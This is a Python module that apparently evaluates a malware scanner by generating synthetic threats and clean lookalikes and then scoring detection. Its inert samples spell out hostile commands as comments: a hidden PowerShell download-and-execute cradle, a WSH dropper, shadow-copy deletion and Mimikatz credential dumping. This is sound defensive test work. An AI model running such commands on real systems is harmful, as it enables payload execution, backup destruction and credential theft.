"""`sentinel eval`: measure the detection pipeline on safe, synthetic material (Phase 3A item 3).

What this is: a labelled corpus generated on the fly, made only of

* the EICAR test string, delivered the ways AMTSO feature-settings checks deliver it
  (plain, renamed, padded, inside zip / nested zip / gzip / tar);
* inert scripts that carry known dropper patterns as text (WSH dropper, PowerShell
  download cradle, shadow-copy wiping, credential-tool command strings) and do nothing;
* disguised file names (double extension, padding, .scr);
* high-entropy files with an executable header (what a packed binary looks like);
* benign lookalikes that share one trait with the above and must stay clean
  (normal scripts, docs that mention PowerShell, compressed data, ordinary archives,
  multi-dot document names, a low-entropy executable stub, ...).

Every file is scanned by the scanner `sentinel scan` builds (same checks, same rules,
same thresholds), with the cache off and an empty allowlist.

What this is NOT: a real-world malware catch rate. Nothing here is malware. The
malicious-labelled samples were written by the same people who wrote the rules, to
exercise the rules; a high score here says the pipeline works end to end, not that
Sentinel catches real threats at that rate. Do not quote it as one.

The source of this module is itself scanned by the false-positive gate, so every
pattern a rule looks for is split into pieces and joined at run time.
"""

from __future__ import annotations

import copy
import gzip
import io
import json
import os
import platform
import random
import sys
import tarfile
import time
import zipfile
from dataclasses import asdict, dataclass, field
from pathlib import Path
from typing import Any

from sentinel.config import Config
from sentinel.scanner.checks import EICAR, Allowlist, gate_score

MALICIOUS, CLEAN = "malicious", "clean"
BASELINE_PATH = Path(__file__).parent / "data" / "eval_baseline.json"
TIERS = ("high", "suspicious", "informational")


def j(*parts: str) -> str:
    """Join pieces so this source never contains the pattern it builds."""
    return "".join(parts)


@dataclass
class Sample:
    name: str  # relative path in the corpus
    label: str  # malicious | clean
    category: str
    description: str
    expect_tier: str | None = None  # a YARA tier that should fire (None: no expectation)
    data: bytes = field(default=b"", repr=False)
    mode: int = 0o644


@dataclass
class Outcome:
    name: str
    label: str
    category: str
    description: str
    score: int
    quarantine: bool  # score >= threshold
    flagged: bool  # score > 0
    checks: list[str]
    tiers: list[str]
    expect_tier: str | None
    tier_hit: bool | None
    error: str | None = None
    why: str = ""  # for a sample below the threshold: what held it back


# ---- the corpus ------------------------------------------------------------------------------
def _zip(members: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for n, d in members.items():
            zf.writestr(n, d)
    return buf.getvalue()


def _tar(members: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        for n, d in members.items():
            ti = tarfile.TarInfo(n)
            ti.size = len(d)
            ti.mtime = 1_700_000_000
            tf.addfile(ti, io.BytesIO(d))
    return buf.getvalue()


def _gz(data: bytes) -> bytes:
    return gzip.compress(data, mtime=0)


INERT = b"' Inert Gleyde Sentinel evaluation sample. Text only; it does nothing if opened.\n"


def corpus(seed: int = 3141) -> list[Sample]:
    rnd = random.Random(seed)
    rand = rnd.randbytes
    wsh = j("WScript", ".Shell")
    xhr = j("MSXML2", ".XMLHTTP")
    run = j(".Ru", "n(")
    stream = j("ADODB", ".Stream")
    ps = j("power", "shell")
    dls = j("Download", "String")
    iex = j("Invoke-", "Expression")
    wc = j("Net.", "WebClient")
    vss = j("vssadmin", " delete", " shadows")
    wbadmin = j("wbadmin", " delete", " catalog")
    mimi = j("Invoke-", "Mimi", "katz")
    lsa = j("lsadump", "::sam")
    sek = j("sekurlsa", "::logonpasswords")

    dropper_js = (f"// {INERT.decode().strip()}\n/*\nvar s = new ActiveXObject(\"{wsh}\");\n"
                  f"var h = new ActiveXObject(\"{xhr}\");\nvar o = new ActiveXObject(\"{stream}\");\n"
                  f"s{run}\"payload.exe\");\n*/\n").encode()
    dropper_vbs = (INERT.decode() + f"' Set s = CreateObject(\"{wsh}\")\n' Set h = CreateObject(\"{xhr}\")\n"
                   f"' s{run}\"x\")\n").encode()
    cradle = (f"# {INERT.decode()[2:].strip()}\n# {ps} -nop -w hidden -c \"{iex} (New-Object {wc}).{dls}"
              f"('http://example.invalid/a')\"\n").encode()
    b64 = "".join(rnd.choice("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789") for _ in range(120))
    enc = f"REM {INERT.decode()[2:].strip()}\nREM {ps} -e {b64}\n".encode()
    wipe = f"REM {INERT.decode()[2:].strip()}\nREM {vss} /all /quiet\nREM {wbadmin}\n".encode()
    cred = f"# {INERT.decode()[2:].strip()}\n# {mimi} -Command '{sek}'\n# {lsa}\n".encode()
    mz = b"MZ\x90\x00" + b"\x00" * 60
    elf = b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 56
    eicar_pad = EICAR + b" " * 20  # trailing whitespace is allowed by the EICAR definition

    m: list[Sample] = [
        Sample("eicar/eicar.com", MALICIOUS, "eicar", "EICAR test file", "high", EICAR),
        Sample("eicar/eicar.txt", MALICIOUS, "eicar", "EICAR renamed to .txt", "high", EICAR),
        Sample("eicar/eicar_padded.com", MALICIOUS, "eicar", "EICAR with allowed trailing whitespace", "high",
               eicar_pad),
        Sample("eicar/eicar_com.zip", MALICIOUS, "archive", "EICAR inside a zip", None,
               _zip({"eicar.com": EICAR})),
        Sample("eicar/eicarcom2.zip", MALICIOUS, "archive", "EICAR inside a zip inside a zip", None,
               _zip({"eicar_com.zip": _zip({"eicar.com": EICAR})})),
        Sample("eicar/eicar.com.gz", MALICIOUS, "archive", "EICAR gzip-compressed", None, _gz(EICAR)),
        Sample("eicar/eicar.tar", MALICIOUS, "archive", "EICAR inside a tar", None, _tar({"eicar.com": EICAR})),
        Sample("scripts/update.js", MALICIOUS, "dropper", "inert WSH dropper pattern (.js)", "suspicious",
               dropper_js),
        Sample("scripts/update.vbs", MALICIOUS, "dropper", "inert WSH dropper pattern (.vbs)", "suspicious",
               dropper_vbs),
        Sample("scripts/cradle.ps1", MALICIOUS, "dropper", "inert PowerShell download cradle", "suspicious",
               cradle),
        Sample("scripts/run.bat", MALICIOUS, "dropper", "inert PowerShell encoded command", "suspicious", enc),
        Sample("scripts/cleanup.bat", MALICIOUS, "dropper", "inert shadow-copy wiping commands", "suspicious",
               wipe),
        Sample("scripts/tools.ps1", MALICIOUS, "dropper", "inert credential-tool command strings", "suspicious",
               cred),
        Sample("archives/scripts.zip", MALICIOUS, "archive", "zip holding the inert .js dropper", None,
               _zip({"update.js": dropper_js})),
        Sample("disguised/invoice.pdf.exe", MALICIOUS, "disguise", "double extension, PE header", None,
               mz + INERT, 0o644),
        Sample("disguised/scan_2024.jpg.scr", MALICIOUS, "disguise", "double extension + screensaver", None,
               mz + INERT),
        Sample("disguised/contract.docx      .exe", MALICIOUS, "disguise", "padded double extension", None,
               mz + INERT),
        Sample("disguised/photos.zip.js", MALICIOUS, "disguise", "archive name hiding a dropper script", None,
               dropper_js),
        Sample("disguised/statement.pdf.exe.gz", MALICIOUS, "archive",
               "gzip holding a double-extension PE stub", None, _gz(mz + INERT)),
        Sample("packed/setup_x64.exe", MALICIOUS, "entropy", "PE header + random body (packed-looking)", None,
               mz + rand(256 * 1024)),
        Sample("packed/helper", MALICIOUS, "entropy", "ELF header + random body, executable bit", None,
               elf + rand(128 * 1024), 0o755),
    ]

    c: list[Sample] = [
        Sample("clean/app.js", CLEAN, "lookalike", "ordinary script", None,
               b"function add(a, b) { return a + b; }\nconsole.log(add(2, 3));\n"),
        Sample("clean/deploy.ps1", CLEAN, "lookalike", "PowerShell admin script, no cradle", None,
               b"Get-ChildItem C:\\logs | Where-Object { $_.Length -gt 1MB } | Remove-Item -WhatIf\n"),
        Sample("clean/ps_notes.md", CLEAN, "lookalike", "docs that mention PowerShell and downloads", None,
               f"# Notes\nUse {ps} to check updates. The {dls[:8]} helper fetches a page.\n".encode()),
        Sample("clean/backup.bat", CLEAN, "lookalike", "lists shadow copies (read-only)", None,
               b"@echo off\nvssadmin list shadows\n"),
        Sample("clean/macro_help.txt", CLEAN, "lookalike", "text naming one dropper object", None,
               f"The {wsh} object can open programs. We do not use it.\n".encode()),
        Sample("clean/report.final.v2.pdf", CLEAN, "lookalike", "multi-dot document name", None,
               b"%PDF-1.7\n% harmless\n" + b" " * 200),
        Sample("clean/archive.zip", CLEAN, "lookalike", "ordinary zip of text files", None,
               _zip({"a.txt": b"hello\n" * 100, "b.csv": b"x,y\n1,2\n" * 50})),
        Sample("clean/data.tar", CLEAN, "lookalike", "ordinary tar", None, _tar({"r.txt": b"report\n" * 200})),
        Sample("clean/logs.gz", CLEAN, "lookalike", "gzip-compressed log", None, _gz(b"INFO ok\n" * 5000)),
        Sample("clean/random.bin", CLEAN, "entropy-lookalike", "random bytes, not executable", None,
               rand(128 * 1024)),
        Sample("clean/photo.jpg", CLEAN, "entropy-lookalike", "JPEG header + random body", None,
               b"\xff\xd8\xff\xe0\x00\x10JFIF\x00" + rand(96 * 1024)),
        Sample("clean/backup.zip", CLEAN, "entropy-lookalike", "zip of random data", None,
               _zip({"blob.bin": rand(64 * 1024)})),
        Sample("clean/installer.exe", CLEAN, "lookalike", "low-entropy PE stub, normal name", None,
               mz + b"This program cannot be run in DOS mode.\r\n" + b"\x00" * 4096),
        Sample("clean/build.sh", CLEAN, "lookalike", "shell script, executable bit", None,
               b"#!/bin/sh\nset -e\nmake all\n", 0o755),
        Sample("clean/eicar_info.txt", CLEAN, "lookalike", "text about EICAR without the string", None,
               b"EICAR publishes a harmless antivirus test file. This note does not contain it.\n"),
        Sample("clean/eicar_partial.txt", CLEAN, "lookalike", "first half of the EICAR string only", None,
               EICAR[:34]),
    ]
    return m + c


def write_corpus(dest: Path, samples: list[Sample]) -> None:
    for s in samples:
        p = dest / s.name
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(s.data)
        try:
            os.chmod(p, s.mode)
        except OSError:
            pass


# ---- scoring ---------------------------------------------------------------------------------
def _eval_config(cfg: Config) -> Config:
    c = copy.deepcopy(cfg)
    c.scanner.odd_locations = []  # the corpus lives in a temp folder: location is not measured
    c.scanner.cache = False
    return c


def run(cfg: Config, workdir: Path, seed: int = 3141) -> dict[str, Any]:
    from sentinel.core import build_scanner

    samples = corpus(seed)
    root = workdir / "corpus"
    write_corpus(root, samples)
    ecfg = _eval_config(cfg)
    sc = build_scanner(ecfg, use_cache=False, workers=1)
    sc.allowlist = Allowlist()
    threshold = ecfg.quarantine.threshold
    by_path = {os.path.normcase(str(Path(r.path).resolve())): r for r in sc.scan(root)}
    outcomes: list[Outcome] = []
    for s in samples:
        r = by_path.get(os.path.normcase(str((root / s.name).resolve())))
        if r is None:
            outcomes.append(Outcome(s.name, s.label, s.category, s.description, 0, False, False, [], [],
                                    s.expect_tier, False if s.expect_tier else None, "not scanned"))
            continue
        tiers = sorted({str((f.info or {}).get("tier")) for f in r.findings
                        if "yara:" in f.check and (f.info or {}).get("tier")})
        outcomes.append(Outcome(
            s.name, s.label, s.category, s.description, r.score, r.score >= threshold, r.score > 0,
            sorted({f.check for f in r.findings}), tiers, s.expect_tier,
            (s.expect_tier in tiers) if s.expect_tier else None, r.error or r.skipped,
            "" if r.score >= threshold else (gate_score(r.findings, threshold)[1]
                                             or f"score {r.score} is below the threshold {threshold}")))
    yara = getattr(sc, "yara_status", None)
    return summarise(outcomes, threshold, {
        "seed": seed, "threshold": threshold, "platform": platform.platform(), "python": sys.version.split()[0],
        "yara_active": bool(yara and getattr(yara, "active", False)),
        "community_ruleset": bool(cfg.rules.use_active_ruleset and (cfg.rulesets_dir / "active").exists()),
        "generated_at": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
    })


def _rate(n: int, d: int) -> float | None:
    return round(100.0 * n / d, 1) if d else None


def summarise(outcomes: list[Outcome], threshold: int, meta: dict[str, Any]) -> dict[str, Any]:
    mal = [o for o in outcomes if o.label == MALICIOUS]
    cln = [o for o in outcomes if o.label == CLEAN]
    cats: dict[str, dict[str, Any]] = {}
    for o in mal:
        c = cats.setdefault(o.category, {"samples": 0, "detected": 0, "flagged": 0})
        c["samples"] += 1
        c["detected"] += o.quarantine
        c["flagged"] += o.flagged
    tiers = {}
    for t in TIERS:
        exp = [o for o in mal if o.expect_tier == t]
        tiers[t] = {"fired_on_malicious": sum(t in o.tiers for o in mal),
                    "fired_on_clean": sum(t in o.tiers for o in cln),
                    "expected": len(exp), "expected_and_fired": sum(bool(o.tier_hit) for o in exp)}
    return {
        "meta": meta,
        "malicious": {"samples": len(mal), "detected": sum(o.quarantine for o in mal),
                      "flagged": sum(o.flagged for o in mal),
                      "detection_rate": _rate(sum(o.quarantine for o in mal), len(mal)),
                      "flag_rate": _rate(sum(o.flagged for o in mal), len(mal))},
        "clean": {"samples": len(cln), "false_positives": sum(o.quarantine for o in cln),
                  "flagged": sum(o.flagged for o in cln),
                  "fp_rate": _rate(sum(o.quarantine for o in cln), len(cln)),
                  "flag_rate": _rate(sum(o.flagged for o in cln), len(cln))},
        "by_category": cats,
        "by_tier": tiers,
        "samples": [asdict(o) for o in outcomes],
    }


# ---- regression baseline ---------------------------------------------------------------------
def compare(result: dict[str, Any], baseline: dict[str, Any]) -> list[str]:
    """Regressions against the committed baseline (empty list: no regression)."""
    out = []
    if result["malicious"]["detected"] < baseline["malicious_detected"]:
        out.append(f"detection fell: {result['malicious']['detected']} of {result['malicious']['samples']} "
                   f"(baseline {baseline['malicious_detected']})")
    if result["clean"]["false_positives"] > baseline["clean_false_positives"]:
        out.append(f"false positives rose: {result['clean']['false_positives']} of {result['clean']['samples']} "
                   f"(baseline {baseline['clean_false_positives']})")
    if result["clean"]["flagged"] > baseline["clean_flagged"]:
        out.append(f"clean files flagged rose: {result['clean']['flagged']} (baseline {baseline['clean_flagged']})")
    missed_now = {s["name"] for s in result["samples"] if s["label"] == MALICIOUS and not s["quarantine"]}
    newly = sorted(missed_now - set(baseline.get("missed", [])))
    if newly:
        out.append("newly missed: " + ", ".join(newly))
    fp_now = {s["name"] for s in result["samples"] if s["label"] == CLEAN and s["quarantine"]}
    new_fp = sorted(fp_now - set(baseline.get("false_positives", [])))
    if new_fp:
        out.append("new false positives: " + ", ".join(new_fp))
    return out


def baseline_from(result: dict[str, Any]) -> dict[str, Any]:
    return {
        "note": "Synthetic corpus only (sentinel eval). Starter rules, no community ruleset. Not a real-world rate.",
        "malicious_samples": result["malicious"]["samples"],
        "malicious_detected": result["malicious"]["detected"],
        "clean_samples": result["clean"]["samples"],
        "clean_false_positives": result["clean"]["false_positives"],
        "clean_flagged": result["clean"]["flagged"],
        "missed": sorted(s["name"] for s in result["samples"] if s["label"] == MALICIOUS and not s["quarantine"]),
        "false_positives": sorted(s["name"] for s in result["samples"] if s["label"] == CLEAN and s["quarantine"]),
    }


def load_baseline(path: Path = BASELINE_PATH) -> dict[str, Any] | None:
    try:
        return json.loads(path.read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return None


# ---- report ----------------------------------------------------------------------------------
LIMITS = """\
## What this measures, and what it does not

- **This measures the pipeline on synthetic material. It is NOT a real-world malware catch rate.**
  No real malware was used. Every "malicious" sample is a harmless file written to look like a threat to
  the checks and rules that Sentinel ships, by the people who wrote those checks and rules. A high number
  here means the scanner, archive handling, YARA tiers and scoring work end to end, nothing more.
- Real threats are packed, obfuscated, new, and written to avoid exactly these patterns. Sentinel's real
  detection rate on them is unknown and is certainly lower than the number above.
- The clean corpus is small and hand-made (lookalikes that share one trait with a threat). Its
  false-positive rate is a regression signal, not a field false-positive rate. The FP gate for the
  community ruleset (DETECTION_REPORT.md) runs over thousands of real clean system files and is the
  better guide to real false positives.
- The location signal ("odd location") is switched off for the run: the corpus sits in a temporary folder.
  Files are freshly written, so "recently changed executable" can fire, as it would for a freshly dropped
  file.
- The community ruleset is used only if one is promoted on this machine (see "Run" below).
- "Detected" means the file reached the quarantine threshold, i.e. `sentinel scan` would quarantine it.
  "Flagged" means it scored above zero (listed in the report, not quarantined).
"""


def render_markdown(result: dict[str, Any]) -> str:
    m, c, meta = result["malicious"], result["clean"], result["meta"]

    def pct(v: float | None) -> str:
        return "n/a" if v is None else f"{v:.1f}%"

    lines = [
        "# Gleyde Sentinel: synthetic detection evaluation",
        "",
        "> **Synthetic material only. Not a real-world malware catch rate.** Read the limits below before "
        "quoting any number from this page.",
        "",
        f"Generated {meta['generated_at']} by `sentinel eval` on {meta['platform']}, Python {meta['python']}. "
        f"Corpus seed {meta['seed']}, quarantine threshold {meta['threshold']}. YARA "
        f"{'active' if meta['yara_active'] else 'NOT active (YARA checks did not run)'}; community ruleset "
        f"{'used' if meta['community_ruleset'] else 'not used (starter rules only)'}.",
        "",
        "## Result",
        "",
        "| | Samples | Would be quarantined | Flagged (score > 0) |",
        "|---|---|---|---|",
        f"| Synthetic threats | {m['samples']} | {m['detected']} ({pct(m['detection_rate'])}) | "
        f"{m['flagged']} ({pct(m['flag_rate'])}) |",
        f"| Clean lookalikes | {c['samples']} | {c['false_positives']} ({pct(c['fp_rate'])}) | "
        f"{c['flagged']} ({pct(c['flag_rate'])}) |",
        "",
        "### By kind of synthetic threat",
        "",
        "| Kind | Samples | Would be quarantined | Flagged |",
        "|---|---|---|---|",
    ]
    for k, v in sorted(result["by_category"].items()):
        lines.append(f"| {k} | {v['samples']} | {v['detected']} | {v['flagged']} |")
    lines += ["", "### By rule tier", "",
              "| Tier | Fired on threats | Fired on clean files | Expected to fire | Expected and fired |",
              "|---|---|---|---|---|"]
    for t, v in result["by_tier"].items():
        lines.append(f"| {t} | {v['fired_on_malicious']} | {v['fired_on_clean']} | {v['expected']} | "
                     f"{v['expected_and_fired']} |")
    lines += ["", "### Every sample", "", "| Sample | Label | What it is | Score | Result | Signals |",
              "|---|---|---|---|---|---|"]
    for s in result["samples"]:
        if s["label"] == MALICIOUS:
            res = "detected" if s["quarantine"] else ("flagged only" if s["flagged"] else "**missed**")
        else:
            res = "**false positive**" if s["quarantine"] else ("flagged" if s["flagged"] else "clean")
        sig = ", ".join(s["checks"]) or "-"
        name = s["name"].replace("|", "\\|")
        lines.append(f"| `{name}` | {s['label']} | {s['description']} | {s['score']} | {res} | {sig} |")
    lines += ["", "## Method", "",
              "1. `sentinel/evaluation.py` generates the corpus from a fixed seed (same bytes every run): "
              "EICAR delivered the ways AMTSO feature-settings checks use (plain, renamed, padded, zip, nested "
              "zip, gzip, tar); inert scripts that contain known dropper text (WSH dropper, PowerShell cradle "
              "and encoded command, shadow-copy wiping, credential-tool commands) as comments; disguised names; "
              "executable headers with random (packed-looking) bodies; and clean lookalikes.",
              "2. The corpus is written to a temporary folder and scanned once by the scanner `sentinel scan` "
              "builds (same checks, rules and threshold), with the scan cache off and an empty allowlist.",
              "3. Each sample's label was fixed when it was written. A threat counts as detected if its score "
              "reaches the quarantine threshold; a clean file counts as a false positive if it does.",
              "4. `tests/test_eval.py` fails if detection falls or false positives rise against "
              "`sentinel/data/eval_baseline.json` (starter rules, no community ruleset).",
              "",
              "AMTSO note: the AMTSO feature-settings checks are web pages that deliver EICAR in different ways; "
              "the samples above reproduce the file-based ones offline. AMTSO's separate potentially-unwanted-"
              "application test file was not included: its exact content could not be verified offline, and a "
              "guessed copy would measure nothing.",
              ""]
    missed = [x for x in result["samples"] if x["label"] == MALICIOUS and not x["quarantine"]]
    if missed:
        lines += ["## Why the misses were missed", "",
                  "By design, a suspicious-tier rule is worth 40-50 points: enough to flag and report a file, not to "
                  "quarantine it alone. A file reaches the threshold when several signals add up, and a score built "
                  "from one kind of signal only is capped just below it; a decisive signal (EICAR, a blocklisted "
                  "hash, a high-tier rule) is enough alone. Packed-looking executables score entropy plus recent "
                  "change only. These samples stopped short:", ""]
        for x in missed:
            lines.append(f"- `{x['name']}` (score {x['score']}): {x.get('why') or 'below the threshold'}")
        lines.append("")
    lines += [LIMITS]
    return "\n".join(lines) + "\n"
